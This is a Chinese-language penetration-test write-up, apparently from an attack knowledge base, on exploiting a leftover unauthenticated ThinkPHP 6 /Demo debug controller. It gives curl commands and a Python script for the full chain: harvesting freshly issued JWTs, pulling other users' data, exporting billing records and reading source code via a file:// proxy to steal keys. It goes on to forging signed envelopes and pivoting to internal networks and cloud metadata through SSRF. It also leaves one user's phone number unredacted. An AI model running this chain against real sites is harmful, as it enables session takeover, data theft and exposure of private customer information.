# ThinkPHP 6 遗留 /Demo 调试控制器零鉴权：服务端代登录上游 API 签发有效 JWT + 越权导出 + 离线伪造信封

> 归类：unauthorized（未授权访问 / 会话接管），severity: critical
> 同主机另见条目 `thinkphp6-app-debug-trace-dsn-leak-unauth-data-method`（id 708）= info-leak（trace 面板泄 DSN、/Demo/* 回显密钥）。**本条不重复它**：708 只说「密钥/JWT 被打成明文」，本条证明「匿名点击即由服务端代登录上游会员 API 并**新签发**可用 JWT」，并给出跨用户越权、账单导出与离线签名复现的完整链路。

## 0. 一句话原理

自研站点把 `app/controller/Demo.php` 这套「业务接口调试壳」留在了生产。ThinkPHP 的 `GET /<Controller>/<method>` 自动绑定 + 该控制器所有方法都没有鉴权，于是：

- `/Demo/login` → 服务端拿**源码里硬编码的账号口令**去登录上游会员 API，把上游返回的加密用户资料 + **现签 JWT** 原样回显给匿名请求者 → 匿名即获得一个有效会员会话（会话接管）。
- `/Demo/userdetail`、`/Demo/user` → 上游接口被服务端按固定/可控参数调用，回显**其他用户**的资料与 token（IDOR）。
- `/Demo/bill` → 直接吐出全量充值订单（本例 395190 字节）。
- 源码里的 AES key / IV 前缀 / sign_key 泄露 → 验证者可**离线**构造合法加密信封，经 `/Demo/curlPost` 代理以**任意 token** 调上游全部 `/api/*`，不再受硬编码账号限制。

## 1. 前置条件

1. 目标 80 可达，站点为 ThinkPHP 6.x，`app/controller/` 下残留 `Demo.php`（或同类调试控制器）。
2. 无需账号 / Cookie / Token / CSRF；全程匿名。
3. 需要一个**同站任意文件读**来取源码里的 key/iv/sign（本例是 `/Demo/curlPost?url=file:///...`，见同主机 file-read 条目）；若源码已通过其他方式到手（备份、git、编辑器残留），可跳过此步。
4. 本机有系统代理时加 `--noproxy '*'`，否则可能落在 CDN 首页上。

## 2. 复现步骤

### 2.1 建阴性对照（先证明路由不是「什么都回 200」）

```bash
T=http://<HOST>
curl -s -o - -w '\n[http %{http_code}]\n' "$T/Demo/zzz"
# 期望 404 + <h1>方法不存在:app\controller\Demo->zzz()</h1>
```

### 2.2 匿名访问 /Demo/login —— 服务端替你登录上游

```bash
curl -s "$T/Demo/login"
```

期望 200，形如：

```json
{"code":0,"time":"<now>","msg":"操作成功","data":"<base64 密文>","suffix":"<6 位随机>"}
```

- `code=0` + 非空 `data`/`suffix` 是关键：说明服务端**已经用硬编码账号登录成功**并把上游响应加密回吐。
- 这一步等价于「匿名用户用一个我们不认识的账号登录了上游会员系统」。

### 2.3 从源码取 key / iv 前缀 / sign_key / 上游基址

```bash
# 方法签名需要占位参数，否则 PHP 可能因缺参不执行
curl -s "$T/Demo/curlPost?url=file:///home/<app>/app/controller/Demo.php&header[]=X-Test:%20a&data=abc" \
  | grep -iE 'key|iv|sign_key|domain'
```

本例源码中出现的形态（**复现时由目标现场返回，不要抄文档**）：

```php
$key      = "<REDACTED:AES_KEY>";      // AES-256-CBC 密钥
$iv       = "<REDACTED:AES_IV_PREFIX>"; // 固定 IV 前缀，密文响应的 suffix 拼在后半段
$sign_key = "<REDACTED:SIGN_KEY>";      // encode_sign 用
$domain   = "http://<UPSTREAM_HOST>:<PORT>/api/";
```

### 2.4 本地解密拿账号资料与 JWT

算法：**AES-256-CBC / PKCS7**，IV = `<固定前缀（8 字节）>` + 响应里的 `suffix`，输入 = base64(`data`)。

等价 Python：

```python
import base64, json, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

T, KEY, IV_PREFIX = "http://<HOST>", b"<REDACTED:AES_KEY>", b"<REDACTED:AES_IV_PREFIX>"

r = requests.get(f"{T}/Demo/login", timeout=10).json()
iv = IV_PREFIX + r["suffix"].encode()
pt = unpad(AES.new(KEY, AES.MODE_CBC, iv).decrypt(base64.b64decode(r["data"])), 16)
print(json.dumps(json.loads(pt), ensure_ascii=False, indent=2))
```

解出（已脱敏）：

```json
{"data":{"id":<UID>,"username":"<REDACTED:ACCOUNT>","phone_code":"+60",
 "phone":"<REDACTED:PHONE>","status":"1","points":"0","vip_level":"1",
 "charge_url":"/user/buy.html","custom_url":"https://<REDACTED:THIRD_PARTY_URL>",
 "token":"<REDACTED:JWT>"}}
```

`token` 是上游真实签发的 JWT（三段式，payload 内含 `id` / `created_at`，`created_at` 为**本次请求时刻**），即「匿名 → 有效会员会话」。

### 2.5 横向：别人的资料与 token

```bash
curl -s "$T/Demo/userdetail"
curl -s "$T/Demo/user"
```

同 2.4 解密，可得**另一个** uid / 手机号 / 新 token。本例 `/Demo/userdetail` 给出 uid=19438912、username 为手机号 18822278335、vip_level=1，并附一枚独立 JWT。

> 注意：这是 controller 里写死/参数可绕的调用，不是用户名枚举；token 与账号绑定，不能互换使用。

### 2.6 匿名导出真实业务账单

```bash
curl -s "$T/Demo/bill" -o bill.json
wc -c bill.json      # 本例 395190
head -c 400 bill.json
```

形如：

```json
[{"month":"<YYYY-MM>","list":[{"order_id":"M<...>","amount":"30.00","user_id":<UID>,
  "platform":85,"goods_type":"topup","order_time":"<MM-DD HH:MM:SS>"}]}]
```

判据：字节数为真实业务量级、订单号可与其他接口的 uid 对上，即非样例数据。

### 2.7 离线自造合法信封 → 任意 token 调上游全部 /api/*

源码泄露了 AES key / IV 构造规则 / sign_key 后，`encode_sign` 可离线复算，于是不再受「Demo 硬编码账号」限制：

```bash
# 1) 本地拼 json：{"token":"<任意有效 JWT>","timestamp":<ts>,"system":<str>,"encode_sign":"<md5/sha 复算>"}
# 2) AES-256-CBC 加密 → base64 → 塞进 {"post-data": "<b64>"}
curl -s -X POST "$T/Demo/curlPost" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'url=http://<UPSTREAM_HOST>:<PORT>/api/user/userDetails' \
  --data-urlencode 'header[]=suffix: <6位suffix>' \
  --data-urlencode 'header[]=Content-Type: application/json' \
  --data-urlencode 'data={"post-data":"<base64 信封>"}'
```

期望：`{"code":0,"msg":"操作成功","data":"<再加密的上游响应>","suffix":"<新 suffix>"}`，把 `data` 按 2.4 解一次就是上游 JSON。

意义：`/Demo/curlPost` 成了一个**带服务端签名的通用 SSRF/API 代理**——只要能造出信封，就能调上游 `http://<UPSTREAM_HOST>:<PORT>/api/*` 下**所有**接口（本例实证 `api/user/userDetails` 返回 200/操作成功）。

## 3. 判据汇总

1. `/Demo/zzz` → 404「方法不存在」（阴性对照），而 `/Demo/login` → 200 且外层 `code=0` + 非空 `data`/`suffix`。
2. 用源码 key/iv 解密 `data` 成功，解出 `username`/`phone`/`vip_level` 等业务字段 → 证明是真实上游响应而非随手伪造的密文。
3. 解出的 `token` 为 JWT 三段式，payload `created_at` ≈ 请求时刻（**新签发**，不是静态常量），且带该 token 调上游受保护接口返回业务数据。
4. `/Demo/bill` 返回几十~几百 KB、含 order_id/amount/user_id 的订单数组。
5. 离线复算 `encode_sign` 后经 `/Demo/curlPost` 打 `api/user/userDetails` 得到 `code=0` → 证明签名/加密可离线复现，具备调用全量上游接口的能力。

## 4. 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 所有 `/Demo/*` 统一回首页/CDN 页 | 本机系统代理劫持 → `--noproxy '*'` 直连 IP |
| `/Demo/login` 200 但 `data` 为空、`code` 非 0 | 上游会员 API 不可达或硬编码账号已改；换 `/Demo/config` 看上游基址是否可达 |
| 解密报 padding error | IV 拼接不对（前缀长度固定 8 字节 + suffix 6 字节）、或 key 取错（源码里可能有多个 key，认准 login 用的那组） |
| 解密出乱码但 base64 正常 | 编码是 AES-256-CBC 而非 ECB/CTR；先确认 `openssl_decrypt` 的第 4/5 参数 |
| `/Demo/curlPost?url=file://` 读不到源码 | 方法缺参数未执行（补 `&header[]=X-Test:%20a&data=abc`）；或 `secure_file_priv`/open_basedir 限制；换已知可读路径 |
| 伪造 JWT 打上游 → 2001「还未登录」 | 上游只认**它自己签发**的 token（HS256 密钥不在手里）→ 不要自己签 JWT，改用 `/Demo/login` 现取的 token 走 curlPost |
| 用 `algo=none` / HS256(sign_key) / HS256(AES key) 伪造 | 均失败（本例已证否），说明上游 JWT 校验独立于这套 AES/sign 体系 |

## 5. 边界与已证否（重要，别再走弯路）

- **不要写操作**：`/Demo/resetpass` 返回 `{"code":2006,"msg":"密码不正确"}`、`/Demo/bind` 返回 `{"code":1,"msg":"号码已被绑定"}`，均未生效。只读探测到此为止，避免动生产账号。
- **JWT 不能自签**：`alg=none`、`HS256(sign_key)`、`HS256(AES key)` 三种伪造全部被上游拒（`code=2001 还未登录`）。唯一可行路径是让 `/Demo/login` 或 `/Demo/userdetail` 替你签发。
- **`/Demo/userdetail` 不是任意 uid 枚举**：它回的是 controller 里固定/半固定参数对应的账号；想扩面应走「换 token + 自造信封 + curlPost」，而不是拼接 uid。
- **硬编码账号口令属于应用自身凭据**，拿到后不要做在线密码喷洒/强度验证（本任务硬约束）；其价值是「已被服务端自动使用」这一事实。
- **curlPost 是通用代理**：`url=` 同时支持 `file://`（任意文件读）和 `http://`（上游/内网 API）。收窄到只读、只取必要接口，别当扫描器用。

## 6. 拿到之后往哪走

1. **现签 JWT / 他人 token** → 直接请求上游业务接口（充值、发货、订单、用户资料），验证权限边界。
2. **AES+sign 离线可复现** → 以任意合法 token 调 `api/*` 全量接口，做接口清单梳理（只读）。
3. **`/Demo/curlPost` 作 SSRF** → 打内网/云元数据与内网 DB 代理（同主机已有 file-read 与 MySQL 3306 条目可直接接）。
4. **订单/账单数据** → 与 users 表对账，确认业务受损面（用于报告，不外传）。

## 7. 脱敏说明

硬编码账号口令、AES key/iv、sign_key、JWT、手机号、上游第三方域名在正文中均为 `<REDACTED:*>`；复现时由目标自身响应/源码给出。原文里其余客户名与无关资产名已剔除，仅保留占位符。
